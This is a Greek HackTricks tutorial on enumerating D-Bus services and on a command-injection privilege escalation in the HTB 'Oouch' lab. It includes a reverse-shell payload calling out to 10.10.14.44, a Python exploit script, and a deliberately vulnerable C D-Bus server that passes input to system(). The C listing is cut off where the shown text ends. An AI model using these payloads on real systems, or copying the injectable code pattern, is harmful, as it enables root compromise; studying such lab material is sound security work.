# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>Απαρίθμηση D-Bus και κλιμάκωση προνομίων μέσω έγχυσης εντολών

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**Απαρίθμηση μέσω GUI**

Το D-Bus χρησιμοποιείται ως μεσολαβητής επικοινωνίας μεταξύ διεργασιών (IPC) στα περιβάλλοντα επιφάνειας εργασίας του Ubuntu. Στο Ubuntu παρατηρείται η ταυτόχρονη λειτουργία πολλών διαύλων μηνυμάτων: του διαύλου συστήματος, που χρησιμοποιείται κυρίως από **προνομιούχες υπηρεσίες για την παροχή υπηρεσιών σχετικών με ολόκληρο το σύστημα**, και ενός διαύλου συνεδρίας για κάθε συνδεδεμένο χρήστη, ο οποίος παρέχει υπηρεσίες σχετικές μόνο με τον συγκεκριμένο χρήστη. Εδώ εστιάζουμε κυρίως στον δίαυλο συστήματος, επειδή σχετίζεται με υπηρεσίες που εκτελούνται με αυξημένα προνόμια (π.χ. ως root), καθώς στόχος μας είναι η κλιμάκωση προνομίων. Σημειώνεται ότι η αρχιτεκτονική του D-Bus χρησιμοποιεί έναν «δρομολογητή» ανά δίαυλο συνεδρίας, ο οποίος είναι υπεύθυνος για την ανακατεύθυνση των μηνυμάτων των πελατών στις κατάλληλες υπηρεσίες, με βάση τη διεύθυνση που καθορίζουν οι πελάτες για την υπηρεσία με την οποία θέλουν να επικοινωνήσουν.<sup>[[1]](#references)</sup>

Οι υπηρεσίες στο D-Bus ορίζονται από τα **αντικείμενα** και τις **διεπαφές** που εκθέτουν. Τα αντικείμενα μοιάζουν με στιγμιότυπα κλάσεων στις συνήθεις γλώσσες OOP, και κάθε στιγμιότυπο αναγνωρίζεται μοναδικά από μια **διαδρομή αντικειμένου**. Αυτή η διαδρομή, όπως μια διαδρομή συστήματος αρχείων, προσδιορίζει μοναδικά κάθε αντικείμενο που εκθέτει η υπηρεσία. Μια βασική διεπαφή για σκοπούς έρευνας είναι η διεπαφή **org.freedesktop.DBus.Introspectable** , η οποία διαθέτει μία μόνο μέθοδο, την Introspect. Αυτή η μέθοδος επιστρέφει μια αναπαράσταση XML των υποστηριζόμενων μεθόδων, σημάτων και ιδιοτήτων του αντικειμένου· εδώ εστιάζουμε στις μεθόδους και παραλείπουμε τις ιδιότητες και τα σήματα.

Για την επικοινωνία με τη διεπαφή D-Bus χρησιμοποιήθηκαν δύο εργαλεία: ένα εργαλείο CLI με όνομα **gdbus** , για την εύκολη κλήση μεθόδων που εκθέτει το D-Bus από σκριπτ, και το [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), ένα εργαλείο GUI βασισμένο στην Python, σχεδιασμένο για την απαρίθμηση των διαθέσιμων υπηρεσιών σε κάθε δίαυλο και την εμφάνιση των αντικειμένων που περιέχει κάθε υπηρεσία.

```bash
sudo apt-get install d-feet
```

Αν ελέγχετε τον **δίαυλο συνεδρίας**, επιβεβαιώστε πρώτα την τρέχουσα διεύθυνση:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Στην πρώτη εικόνα εμφανίζονται οι υπηρεσίες που είναι καταχωρισμένες στον δίαυλο συστήματος D-Bus, με επισημασμένο το **org.debin.apt** αφού επιλεγεί το κουμπί System Bus. Το D-Feet αναζητά αντικείμενα σε αυτή την υπηρεσία και εμφανίζει τις διεπαφές, τις μεθόδους, τις ιδιότητες και τα σήματα των επιλεγμένων αντικειμένων, όπως φαίνεται στη δεύτερη εικόνα. Παρουσιάζεται επίσης αναλυτικά η υπογραφή κάθε μεθόδου.

Ένα αξιοσημείωτο χαρακτηριστικό είναι η εμφάνιση του **αναγνωριστικού διεργασίας (pid)** και της **γραμμής εντολών** της υπηρεσίας, χρήσιμη για την επιβεβαίωση του αν η υπηρεσία εκτελείται με αυξημένα προνόμια, κάτι σημαντικό για τη συνάφεια της έρευνας.

**Το D-Feet επιτρέπει επίσης την κλήση μεθόδων**: οι χρήστες μπορούν να εισάγουν εκφράσεις Python ως παραμέτρους, τις οποίες το D-Feet μετατρέπει σε τύπους D-Bus πριν τις διαβιβάσει στην υπηρεσία.

Ωστόσο, σημειώστε ότι **ορισμένες μέθοδοι απαιτούν έλεγχο ταυτότητας** πριν μας επιτρέψουν να τις καλέσουμε. Θα αγνοήσουμε αυτές τις μεθόδους, καθώς εξαρχής στόχος μας είναι να κλιμακώσουμε τα προνόμιά μας χωρίς διαπιστευτήρια.

Σημειώστε επίσης ότι ορισμένες υπηρεσίες ρωτούν μια άλλη υπηρεσία D-Bus, με όνομα org.freedeskto.PolicyKit1, αν πρέπει να επιτραπεί σε έναν χρήστη να εκτελέσει ορισμένες ενέργειες.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Απαρίθμηση μέσω γραμμής εντολών**

### <span class="translation-source-anchor" id="list-service-objects"></span>Καταχώριση αντικειμένων υπηρεσίας

Μπορείτε να καταχωρίσετε τις ανοιχτές διεπαφές D-Bus με:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Οι υπηρεσίες που επισημαίνονται ως **`(activatable)`** παρουσιάζουν ιδιαίτερο ενδιαφέρον, επειδή **δεν εκτελούνται ακόμη**, αλλά ένα αίτημα στον δίαυλο μπορεί να τις εκκινήσει κατόπιν ζήτησης. Μην περιοριστείτε στο `busctl list`· αντιστοιχίστε αυτά τα ονόματα στα πραγματικά εκτελέσιμα αρχεία που θα εκτελούσαν.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Έτσι θα διαπιστώσετε γρήγορα ποια διαδρομή `Exec=` θα εκκινηθεί για ένα ενεργοποιήσιμο όνομα και με ποια ταυτότητα. Αν το εκτελέσιμο αρχείο ή η αλυσίδα εκτέλεσής του δεν προστατεύεται επαρκώς, ακόμη και μια ανενεργή υπηρεσία μπορεί να αποτελέσει οδό κλιμάκωσης προνομίων.

Για μια προνομιούχα υπηρεσία απεικόνισης USB, συσχετίστε το όνομά της στον δίαυλο συστήματος με την **ενεργή** πολιτική για την ενέργεια εγγραφής εικόνας. Ένας παλιός κανόνας προμηθευτή μπορεί να παραχωρεί σε μια διαχειριστική ομάδα Unix το `ResultActive=yes` χωρίς αίτημα κωδικού πρόσβασης· επιβεβαιώστε ότι ο τρέχων λογαριασμός ανήκει σε αυτή την ομάδα, ότι η συνεδρία είναι ενεργή, ότι ο κανόνας έχει πράγματι φορτωθεί και δεν έχει παρακαμφθεί, και ότι το εγκατεστημένο βοηθητικό πρόγραμμα εξακολουθεί να δέχεται διαδρομές προέλευσης και προορισμού που επιλέγει ο καλών. Η περιγραφή της υπηρεσίας ή μια παλιά έκδοση του πακέτου από μόνη της δεν αποδεικνύει τη δυνατότητα αυθαίρετης πρόσβασης σε αρχεία. Η απουσία περιγραφής ενεργοποίησης δεν αποκλείει επίσης το ενδεχόμενο να εκτελείται ήδη η υπηρεσία. Εξετάστε τα σταθερά αρχεία πολιτικής και υπηρεσίας χωρίς να καλέσετε τη μέθοδο εγγραφής εικόνας· δείτε την [αρχική ανάλυση της υπηρεσίας](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Συνδέσεις

[Από τη Wikipedia:](https://en.wikipedia.org/wiki/D-Bus) Όταν μια διεργασία δημιουργεί σύνδεση με έναν δίαυλο, ο δίαυλος αποδίδει στη σύνδεση ένα ειδικό όνομα διαύλου, το οποίο ονομάζεται _μοναδικό όνομα σύνδεσης_. Τα ονόματα διαύλου αυτού του τύπου είναι αμετάβλητα—είναι εγγυημένο ότι δεν θα αλλάξουν όσο υπάρχει η σύνδεση—και, το σημαντικότερο, δεν μπορούν να επαναχρησιμοποιηθούν κατά τη διάρκεια ζωής του διαύλου. Αυτό σημαίνει ότι καμία άλλη σύνδεση με αυτόν τον δίαυλο δεν θα λάβει ποτέ το ίδιο μοναδικό όνομα σύνδεσης, ακόμη κι αν η ίδια διεργασία κλείσει τη σύνδεση με τον δίαυλο και δημιουργήσει καινούργια. Τα μοναδικά ονόματα σύνδεσης αναγνωρίζονται εύκολα, επειδή αρχίζουν με τον χαρακτήρα άνω και κάτω τελείας, ο οποίος διαφορετικά δεν επιτρέπεται.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Πληροφορίες αντικειμένου υπηρεσίας

Στη συνέχεια, μπορείτε να λάβετε ορισμένες πληροφορίες για τη διεπαφή με:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Συσχετίστε επίσης το όνομα διαύλου με τη μονάδα `systemd` και τη διαδρομή του εκτελέσιμου αρχείου:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Έτσι απαντάται το κρίσιμο επιχειρησιακό ερώτημα κατά την κλιμάκωση προνομίων: **αν μια κλήση μεθόδου πετύχει, ποιο πραγματικό εκτελέσιμο αρχείο και ποια μονάδα θα εκτελέσουν την ενέργεια;**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Εμφάνιση διεπαφών ενός αντικειμένου υπηρεσίας

Πρέπει να διαθέτετε επαρκή δικαιώματα.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Επιθεώρηση διεπαφής ενός αντικειμένου υπηρεσίας

Σημειώστε ότι σε αυτό το παράδειγμα επιλέχθηκε η πιο πρόσφατη διεπαφή που εντοπίστηκε με την παράμετρο `tree` (_βλ. προηγούμενη ενότητα_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Σημειώστε τη μέθοδο `.Block` της διεπαφής `htb.oouch.Block` (αυτή που μας ενδιαφέρει). Το «s» στις άλλες στήλες μπορεί να σημαίνει ότι αναμένεται συμβολοσειρά.

Προτού δοκιμάσετε κάτι επικίνδυνο, επικυρώστε πρώτα μια μέθοδο **με προσανατολισμό στην ανάγνωση** ή άλλη μέθοδο χαμηλού κινδύνου. Έτσι διακρίνονται καθαρά τρεις περιπτώσεις: λανθασμένη σύνταξη, προσβάσιμη αλλά μη εξουσιοδοτημένη μέθοδος ή προσβάσιμη και επιτρεπόμενη μέθοδος.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Συσχέτιση μεθόδων D-Bus με πολιτικές και ενέργειες

Η ενδοσκόπηση σάς λέει **τι** μπορείτε να καλέσετε, αλλά δεν σας λέει **γιατί** μια κλήση επιτρέπεται ή απορρίπτεται. Για ουσιαστική διαλογή πιθανών κλιμακώσεων προνομίων, συνήθως χρειάζεται να εξετάσετε **και τα τρία επίπεδα μαζί**:

1. **Μεταδεδομένα ενεργοποίησης** (αρχεία `.service` ή `SystemdService=`) για να μάθετε ποιο εκτελέσιμο αρχείο και ποια μονάδα θα εκτελεστούν στην πράξη.
2. **Πολιτική XML του D-Bus** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) για να μάθετε ποιος μπορεί να `own`, να `send_destination` ή να `receive_sender`.
3. **Αρχεία ενεργειών του Polkit** (`/usr/share/polkit-1/actions/*.policy`) για να μάθετε το προεπιλεγμένο μοντέλο εξουσιοδότησης (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Χρήσιμες εντολές:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Μην** υποθέτετε ότι υπάρχει αντιστοίχιση 1:1 ανάμεσα σε μια μέθοδο D-Bus και μια ενέργεια Polkit. Η ίδια μέθοδος μπορεί να επιλέγει διαφορετική ενέργεια ανάλογα με το αντικείμενο που τροποποιείται ή το περιβάλλον εκτέλεσης. Επομένως, η πρακτική διαδικασία είναι:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` και αναζήτηση στα σχετικά αρχεία `.policy`
3. δοκιμές χαμηλού κινδύνου σε πραγματικό χρόνο με `busctl call`, `gdbus call` ή `dbusmap --enable-probes --null-agent`

Οι υπηρεσίες διαμεσολάβησης ή συμβατότητας χρειάζονται ιδιαίτερη προσοχή. Ένας **διαμεσολαβητής που εκτελείται ως root** και προωθεί αιτήματα σε άλλη υπηρεσία D-Bus μέσω της δικής του προϋπάρχουσας σύνδεσης μπορεί άθελά του να κάνει το backend να θεωρεί ότι κάθε αίτημα προέρχεται από UID 0, εκτός αν επαληθευτεί εκ νέου η ταυτότητα του αρχικού καλούντος.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Διεπαφή παρακολούθησης/καταγραφής

Με αρκετά δικαιώματα (δεν αρκούν μόνο τα δικαιώματα `send_destination` και `receive_sender`) μπορείτε να **παρακολουθήσετε μια επικοινωνία D-Bus**.

Για να **παρακολουθήσετε** μια **επικοινωνία** , θα πρέπει να είστε **root.** Αν εξακολουθείτε να αντιμετωπίζετε προβλήματα ως root, ελέγξτε [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) και [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Αν γνωρίζετε πώς να ρυθμίσετε ένα αρχείο ρυθμίσεων D-Bus ώστε να **επιτρέπεται σε μη root χρήστες να παρακολουθούν κρυφά** την επικοινωνία, παρακαλώ **επικοινωνήστε μαζί μου**!

Διαφορετικοί τρόποι παρακολούθησης:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

Στο ακόλουθο παράδειγμα παρακολουθείται η διεπαφή `htb.oouch.Block` και το **μήνυμα «**_**lalalalal**_**» αποστέλλεται μέσω κακής επικοινωνίας**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Μπορείτε να χρησιμοποιήσετε το `capture` αντί για το `monitor` για να αποθηκεύσετε τα αποτελέσματα σε αρχείο **pcapng** που μπορεί να ανοίξει το Wireshark:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Φιλτράρισμα όλου του θορύβου <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Αν υπάρχει υπερβολικά πολλή πληροφορία στο bus, δώστε έναν κανόνα αντιστοίχισης ως εξής:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Μπορούν να οριστούν πολλοί κανόνες. Αν ένα μήνυμα αντιστοιχεί σε _οποιονδήποτε_ από τους κανόνες, θα εκτυπωθεί. Για παράδειγμα:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Δείτε την [τεκμηρίωση του D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html) για περισσότερες πληροφορίες σχετικά με τη σύνταξη των κανόνων αντιστοίχισης.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Περισσότερα

Το `busctl` έχει ακόμη περισσότερες επιλογές· [**δείτε τις όλες εδώ**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Ευάλωτο σενάριο**

Ως χρήστης **qtc στον κεντρικό υπολογιστή «oouch» από το HTB** , μπορείτε να βρείτε ένα **μη αναμενόμενο αρχείο διαμόρφωσης D-Bus** στη θέση _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Από την προηγούμενη διαμόρφωση παρατηρήστε ότι **θα πρέπει να είστε ο χρήστης `root` ή `www-data` για να στέλνετε και να λαμβάνετε πληροφορίες** μέσω αυτής της επικοινωνίας D-BUS.

Ως χρήστης **qtc** μέσα στο κοντέινερ Docker **aeb4525789d8** , μπορείτε να βρείτε σχετικό με το dbus κώδικα στο αρχείο _/code/oouch/routes.py._ Αυτό είναι το ενδιαφέρον τμήμα κώδικα:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Όπως βλέπετε, **συνδέεται σε μια διεπαφή D-Bus** και στέλνει στη **συνάρτηση «Block»** τη διεύθυνση «client_ip».

Στην άλλη πλευρά της σύνδεσης D-Bus εκτελείται ένα μεταγλωττισμένο δυαδικό αρχείο C. Αυτός ο κώδικας **ακούει** στη σύνδεση D-Bus **για διευθύνσεις IP και καλεί το iptables μέσω της συνάρτησης `system`** για να αποκλείσει τη συγκεκριμένη διεύθυνση IP.\
**Η κλήση της `system` είναι σκόπιμα ευάλωτη σε έγχυση εντολών**, οπότε ένα ωφέλιμο φορτίο όπως το παρακάτω θα δημιουργήσει ένα αντίστροφο κέλυφος: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Εκμεταλλευτείτε την ευπάθεια

Στο τέλος αυτής της σελίδας θα βρείτε τον **πλήρη κώδικα C της εφαρμογής D-Bus**. Μέσα σε αυτό μπορείτε να βρείτε, μεταξύ των γραμμών 91–97, **πώς η `D-Bus object path`** **και το `interface name`** **καταχωρίζονται**. Αυτές οι πληροφορίες είναι απαραίτητες για την αποστολή πληροφοριών στη σύνδεση D-Bus:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Επίσης, στη γραμμή 57 μπορείτε να δείτε ότι **η μόνη καταχωρισμένη μέθοδος** για αυτή την επικοινωνία D-Bus ονομάζεται `Block`(_**Γι’ αυτό, στην επόμενη ενότητα, τα ωφέλιμα φορτία θα σταλούν στο αντικείμενο υπηρεσίας `htb.oouch.Block`, στη διεπαφή `/htb/oouch/Block` και στη μέθοδο με όνομα `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Ο παρακάτω κώδικας Python στέλνει το ωφέλιμο φορτίο στη σύνδεση D-Bus, στη μέθοδο `Block`, μέσω της `block_iface.Block(runme)` (_σημειώστε ότι προέρχεται από το προηγούμενο τμήμα κώδικα_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl και dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- Το `dbus-send` είναι ένα εργαλείο για την αποστολή μηνυμάτων στο «Message Bus».
- Message Bus – Λογισμικό που χρησιμοποιούν τα συστήματα για να διευκολύνουν την επικοινωνία μεταξύ εφαρμογών. Σχετίζεται με το Message Queue (τα μηνύματα ταξινομούνται σε σειρά), αλλά στο Message Bus τα μηνύματα αποστέλλονται με βάση ένα μοντέλο συνδρομών και επίσης πολύ γρήγορα.
- Η επιλογή «-system» δηλώνει ότι πρόκειται για μήνυμα συστήματος και όχι για μήνυμα συνεδρίας (που είναι η προεπιλογή).
- Η επιλογή «–print-reply» χρησιμοποιείται για να εμφανίσει σωστά το μήνυμά μας και να λάβει τυχόν απαντήσεις σε ευανάγνωστη μορφή.
- «–dest=Dbus-Interface-Block»: Η διεύθυνση της διεπαφής Dbus.
- «–string:» – Ο τύπος μηνύματος που θέλουμε να στείλουμε στη διεπαφή. Υπάρχουν διάφορες μορφές αποστολής μηνυμάτων, όπως double, bytes, booleans, int και objpath. Σε αυτό το πλαίσιο, το «object path» είναι χρήσιμο όταν θέλουμε να στείλουμε τη διαδρομή ενός αρχείου στη διεπαφή D-Bus. Σε αυτήν την περίπτωση, μπορούμε να χρησιμοποιήσουμε ένα ειδικό αρχείο (FIFO) για να περάσουμε μια εντολή στη διεπαφή με το όνομα ενός αρχείου. «string:;» – Αυτό καλεί ξανά τη διαδρομή του αντικειμένου, όπου τοποθετούμε το αρχείο/την εντολή reverse shell του FIFO.

_Σημειώστε ότι στο `htb.oouch.Block.Block`, το πρώτο μέρος (`htb.oouch.Block`) αναφέρεται στο αντικείμενο της υπηρεσίας και το τελευταίο μέρος (`.Block`) αναφέρεται στο όνομα της μεθόδου._

### <span class="translation-source-anchor" id="c-code"></span>Κώδικας C

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
